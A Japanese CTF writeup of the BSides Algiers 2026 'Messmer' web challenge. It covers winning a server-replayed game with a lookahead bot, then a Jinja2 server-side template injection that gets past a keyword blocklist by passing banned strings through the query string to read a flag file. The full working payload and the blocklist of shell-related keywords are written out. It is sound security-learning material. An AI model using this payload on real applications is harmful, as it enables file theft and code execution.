---
title: "SSTI と禁止語の検査のすり抜け｜BSides Algiers 2k26 Messmer writeup"
slug: bsides-2k26-web-elden-lord-messmer
date: 2026-12-19
kind: writeup
field: security
summary: "禁止語つきの Jinja2 テンプレート注入の問題。再生で検証される弾幕ゲームを先読みのプログラムで勝って入口を開け、禁止語をクエリ文字列に逃がして flag.txt を読むまでの記録。"
comment: "弾幕ゲームを先読みで勝つところから始まるの、入口が凝りすぎてる。禁止語をクエリ文字列に逃がす手は覚えておきたい。"
draft: true
status: "⏳ 2027/01/03 公開予定"
queue: 12
---

BSides Algiers 2k26 CTF の web の問題「Elden Lord: Messmer the Impaler」の writeup。禁止語の検査をくぐる Jinja2 のテンプレート注入が主題で、そこへたどり着く前に、サーバーが再生して検証するゲームに勝つ必要がある。

> Don the armor that does not burn, and stand before Messmer in the Shadow Keep.
> His flame reads aloud what is written before it, yet recoils from every blasphemy.
> Speak a decree pure enough to pass the wards, and sharp enough to bite.

- 接続先: `https://web-elden-lord.challenges.bsides.shellmates.club`（Elden Lord の連作で共通のサイト）
- 配布物: `dist.zip`（`app.py`・`start.sh`・`Dockerfile`・`docker-compose.yml`・`requirements.txt`・`README.md`）。Flask + Jinja2 の小さなアプリ 1 つ
- タグ: web, ssti, jinja2, filter-bypass, game-replay
- フラグ: `shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}`

## 最初に見たもの

配布の `app.py`（要点だけ）:

```python
env = Environment()

WARDS = [
    "{{", "}}",
    "_", ".", "[", "]", "'", '"', "\\", "~",
    "class", "base", "mro", "subclass", "global", "builtin", "import",
    "os", "popen", "system", "subprocess", "eval", "exec", "open", "read",
    "flag", "config", "self", "lipsum", "cycler", "url", "flashed",
    "getattr", "char", "chr",
]

def warded(s: str):
    low = s.lower()
    return next((w for w in WARDS if w in low), None)

@app.post("/decree")
def decree():
    d = request.values.get("decree", "")
    bad = warded(d)                                       # (1) 調べるのは decree の値だけ
    if bad is not None:
        return {..., "warded": True, ...}, 400
    if len(d) > 8000:
        return {...}, 400
    try:
        out = env.from_string(d).render(request=request)  # (2) 入力をテンプレートとして評価
        return {"speaker": "Messmer, the Impaler", "flame": out}
```

`start.sh` から、フラグの置き場も分かる:

```sh
printf '%s\n' "$MESSMER_FLAG" > /srv/flag.txt
exec gunicorn -b 0.0.0.0:7000 -w 2 --timeout 30 --access-logfile - app:app
```

ところが本番のサイトには `/decree` が無い（`Cannot POST /decree` の 404）。応答ヘッダーは `Server: EldenPortalProxy`・`X-Powered-By: Express` で、入口はログイン画面。配布の Flask アプリは、大きなサイトの奥に置かれていて、そこまで進まないと触れない作りだった。

## 穴

1. **SSTI（サーバー側テンプレート注入）**。利用者の文章を `env.from_string(d).render(...)` でそのまま Jinja2 のテンプレートとして評価している。式を書けばサーバーの中で計算される。
2. **禁止語の検査が `decree` の値しか見ていない**。クエリ文字列（URL の `?` 以降）のほかの値は素通り。しかもテンプレートに `request` が渡されているので、式の中から `request.args` 経由でその値を取り出せる。禁止語を含む文字列は、すべてクエリ文字列に逃がせばよい。
3. 禁止語の一覧にも抜けがある: `{{ }}` は禁止でも `{% %}` は使える。`.` と `[ ]` は禁止でも `|attr(...)` は使える。引用符は禁止でも、文字列を作るほかの手がある。

## 攻め方

### 1. 影の地まで進む

登録 → ログイン → 序章を済ませる → 影の地への「渡り」の映像を見た扱いにする、の順。どの API を呼べばよいかは、各ページが読み込んでいる JavaScript に書いてある（`crossing.js` の `fetch(BASE + '/api/crossing/seen', ...)` など）。

```
POST /register                        (form: username, email, password)
POST /login                           (form: email, password)
POST /api/prologue/complete           (JSON: {})
POST /lands-between/api/crossing/seen (JSON: {})
GET  /lands-between/                  → 影の地の地図
```

JSON を送る POST は `Content-Type: application/json` を付けること。

地図には「The Furnace（炉）」と「Shadow Keep（影の城）」がある。`/lands-between/shadow-keep` を開くと、門は閉じていた:

> The gate of the Shadow Keep is shut, and behind it Messmer keeps his crusade. Iron will not hold against his flame. To the Furnace first: the armor waits there, and it does not burn.

問題文の「燃えない鎧」は、炉で手に入れる持ち物のことだった。

### 2. 炉のゲームの仕組みを読む

`/lands-between/furnace` は、ブラウザで遊ぶボス戦（弾をよけながら撃つゲーム）。勝つと鎧がもらえる。通信は `furnace-client.js` にあった:

```js
const r = await api('begin', { phase: 1 });          // POST /lands-between/api/furnace/begin
runId = r.body.runId;
sim = F.createSim(1, r.body.seed);                   // サーバーが決めた種で始める
...
const fin = api('finish', { runId, log: F.encodeInputs(inputs, n), hash: F.stateHash(sim) });
```

ゲームの計算は `furnace-sim.js`（486 行）に全部入っていて、冒頭にこう書いてある:

```js
// This file is the whole game *logic*. The browser runs it to play; the server runs the very
// same file to replay a submitted run and decide whether the armor is earned. The client sends
// only the buttons held on each tick; the outcome is recomputed server-side from a seed the
// server chose.
```

つまり、送るのは「各ティック（1/60 秒）に押していたボタン」だけで、勝敗はサーバーが同じプログラムで再生して決める。「勝った」と嘘をつく手は効かない。

そのかわり、乱数は種から決まる自前のもの（mulberry32）だけで、`Math.random` も時刻も使っていない。**種が分かれば、この先に何が飛んでくるかは完全に決まっている**。なら、手で遊ばなくても、先を読んで動くプログラムに解かせればよい。

読んで拾った数字:

| 項目 | 値 |
|---|---|
| 自分の体力 | 3 |
| ボスの体力 | 1400 + 1400 + 1250（3 段階） |
| 矢 | 6 ティックに 1 本、1 本 4 ダメージ |
| ゲージ | 与えたダメージ 160 ごとに 1 枚、5 枚で必殺（260 ダメージ。落ちるまでの 212 ティックは無敵で、ボスも動かない） |
| 青く光る弾 | ダッシュで受けると「パリィ」。ゲージが 1 枚増える |
| 制限時間 | 300 秒（18000 ティック） |

### 3. 先読みで勝つプログラムを書く

考え方は単純で、「いろいろな動きを実際に試して、当たらず、いちばん削れるものを選ぶ」。

- 4 ティックごとに、最初の一手の候補（移動 9 方向 × ダッシュする／しない）を並べる。
- 候補ごとにゲームの状態を丸ごと複製し、その一手のあと「ある方向へ 10・24・64 ティック進んで止まる」の続きを 64 ティック先まで走らせる。
- 走らせた結果に点を付け、いちばん良い続きの点をその候補の点にする。点は「削った量 + ゲージ × 0.35 − 被弾 × 3000」。死んだら大きな減点。
- 矢は撃ちっぱなし。ゲージが 5 枚たまったら必殺を押す。

```js
const score = (st) => st.status === 'dead' ? -1e9 + st.tick
  : (st.status === 'won' ? 1e6 : 0) + F.progress(st) * 4050 + st.meter * 0.35
    - st.hits * 3000 - Math.abs(st.p.x - 300) * 0.01;

for (const m of MOVES) for (const dash of (s.prevIn & 32) ? [0] : [0, 32]) {
  const a = 16 | m | dash | sup;                       // 16 = 撃つ
  const c1 = clone(s); run(c1, a, 1); run(c1, a & ~32 & ~128, STEP - 1);
  let b = -Infinity;
  if (c1.status !== 'play') b = score(c1);
  else for (const d of MOVES) for (const k of (d === 0 ? [H] : KS)) {
    const c2 = clone(c1); run(c2, 16 | d, k); run(c2, 16, H - k);
    const sc = score(c2); if (sc > b) b = sc;
  }
  if (dash) b -= 1;                                    // ダッシュの無駄打ちを少しだけ嫌う
  if (b > best) { best = b; bestA = a; }
}
```

ダッシュと必殺は「押した瞬間」にだけ効く（`pressed = input & ~s.prevIn`）ので、1 ティックだけ立てて次で下ろしている。

複製には乱数の状態も入っているので、先読みは「予想」ではなく本番と同じ未来になる。パリィをわざわざ教えなくても、ゲージが増える分だけ点が上がるので、勝手に狙ってくれた。

サイトから落とした `furnace-sim.js` は、手元の機械で直接は動かさず、通信を切ったコンテナの中で動かした:

```
docker run --rm --network none --memory 1g --cpus 2 -v .../sim:/sim:ro \
    node:22-alpine node /sim/bot.mjs <seed>
```

まず適当な種（12345）で試したら、27 秒ほどで、無傷の勝ち（5560 ティック）が出た。

### 4. 本番の種で勝って、鎧をもらう

`begin` の応答（保存してあるもの）:

```
{"runId":"d2a9d019d38775d08c9b538c68da87f5","seed":2433358091,"phase":1,"tickHz":60}
```

この種で走らせた結果（記録そのものは長いので省く）:

```
{'status': 'won', 'cause': None, 'ticks': 5300, 'hp': 3, 'hits': 0, 'parries': 7, 'supers': 4,
 'n': 5300, 'hash': 'ad15efb6',
 'check': {'phase': 1, 'status': 'won', 'ticks': 5300, 'cause': None, 'hp': 3, 'hash': 'ad15efb6'}}
```

5300 ティック（約 88 秒ぶん）・被弾 0・パリィ 7 回・必殺 4 回。`check` は、できた記録を `replay` で頭から再生し直したもので、結果と一致している。

これを `{runId, log, hash}` として `finish` に送ると、鎧が手に入ったという応答（`armor` が `true`）が返った。この応答の本文は保存していない。

「88 秒かかるはずの勝負を数秒で出したら怪しまれるかもしれない」と考えて、`begin` からゲーム内の経過時間ぶん待ってから送った。そういう検査が本当にあるかどうかは確かめていない。

### 5. 影の城で、読み上げを確かめる

鎧を持って `/lands-between/shadow-keep` を開き直すと、入力欄が出た。ページの中のスクリプト:

```js
// The flame console. The full rite needs words smuggled through the query string —
// set them in this page's URL (?x=...&cmd=...) and they ride along with thy decree.
var r=await fetch('/lands-between/api/messmer/decree'+location.search,
    {method:'POST',headers:{'Content-Type':'application/json'},
     body:JSON.stringify({decree:document.getElementById('decree').value})});
```

本番の入口は `POST /lands-between/api/messmer/decree`（JSON の `decree`）で、**クエリ文字列がそのまま奥の Flask まで届く**。「穴」の 2 番がそのまま使える。

まず無害な式で、評価されることを確かめた。`{{ }}` は禁止なので `{% print(...) %}` を使う。

```
decree = {% print(7*7) %} Arise
```

```
{"flame":"49 Arise","speaker":"Messmer, the Impaler"}
```

### 6. 禁止語を使わずに `flag.txt` を読む

やりたいことは、ふつうの Python で書けばこれ:

```python
request.application.__globals__["__builtins__"]["open"]("/srv/flag.txt").read()
```

`request.application` は関数なので `__globals__`（その関数がいるモジュールの変数の一覧）を持っていて、そこから `__builtins__`（組み込み関数の一覧）→ `open` とたどれる。ただし `.`・`_`・`[`・引用符・`open`・`read`・`flag`・`global`・`builtin` が全部禁止語。次の置き換えでよけた:

| 使いたいもの | 禁止の理由 | 置き換え |
|---|---|---|
| `{{ 式 }}` | `{{` | `{% print(式) %}` |
| `x.名前` | `.` | `x\|attr(名前の文字列)` |
| `x["鍵"]` | `[` | `x\|attr("__getitem__")("鍵")` |
| 文字列 `"args"` | 引用符 | `dict(args=1)\|list\|first`（辞書の鍵の一覧の先頭 = `"args"`） |
| `"__globals__"` など | `_` と禁止語 | クエリ文字列に入れて `request.args.get(...)` で受け取る |

最後の 2 つの組み合わせが肝。引用符なしで作れる文字列は「禁止語を含まない識別子」だけだが、`args` と `get` と 1 文字の名前さえ作れれば、あとは何でもクエリ文字列から取り寄せられる。

```jinja
{% set a = request|attr(dict(args=1)|list|first) %}
{% set g = a|attr(dict(get=1)|list|first) %}
```

これで `g` は `request.args.get`。以下 `g(dict(a=1)|list|first)` は `request.args.get("a")` の意味になる。これを `K(a)` と略すと、送った `decree` はこう（実際は 1 行で、略さずに書く）:

```jinja
{% set a = ... %}{% set g = ... %}{% print(request|attr(K(a))|attr(K(b))|attr(K(c))(K(d))|attr(K(c))(K(e))(K(f))|attr(K(h))()) %}
```

クエリ文字列:

```
?a=application&b=__globals__&c=__getitem__&d=__builtins__&e=open&f=/srv/flag.txt&h=read
```

フラグの場所 `/srv/flag.txt` は、配布の `start.sh` と `Dockerfile`（`WORKDIR /srv`）から。

送る前に、手元で禁止語の一覧と突き合わせておく（`request` や `first` の中に禁止語がたまたま入っていないかは、目では見落とす）:

```python
bad = [w for w in WARDS if w in decree.lower()]
assert not bad, bad
```

## 実行結果

`resp_full.bin`（保存してある応答の全文）:

```
{"flame":"shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}\n","speaker":"Messmer, the Impaler"}
```

末尾の `\n` は、`start.sh` の `printf '%s\n'` が付けた改行。応答は ASCII だけで、見えない文字は混ざっていなかった（この大会はページに偽のフラグを隠していることがあるので、バイト列で確かめた）。

コマンドは実行していない。ファイルを 1 つ読んだだけで足りた。

## つまずいた点

- 配布のとおりに `/decree` を叩いても 404。配布のアプリは連作のサイトの奥にあり、入口の探し直しから始まった。手がかりは全部、各ページが読み込む JavaScript の中にあった。
- 「鎧」が弾幕ゲームの勝利だとは思っていなかった。最初は特別なヘッダーや権限を疑った（HTML のコメントに "portal-key header" という言葉もある）が、結局このアカウントでは不要だった。
- ゲームは再生で検証されるので、結果のでっち上げは効かない。ここで「ずるの穴」を探して時間を使うより、`furnace-sim.js` を読み切って正面から解くほうが早かった。
- `finish` の応答を保存していなかった。あとで writeup に貼るものは、その場でファイルに落としておく。

## 学び

- 禁止語の検査は、**どの入力を調べているか**を先に見る。調べていない入力（ここではクエリ文字列）をテンプレートの中から読めるなら、一覧をどれだけ長くしても意味がない。
- Jinja2 の言い換え: `{{ }}` → `{% print() %}`、`.` と `[]` → `|attr()`、引用符なしの文字列 → `dict(名前=1)|list|first`。
- 「サーバーが再生して検証するゲーム」は、種と計算が公開されていれば未来が全部見える。状態を複製して先を試すだけの素朴な探索で、無傷で勝てた。
- 外から落としたプログラムを動かすときは、通信を切ったコンテナの中で。
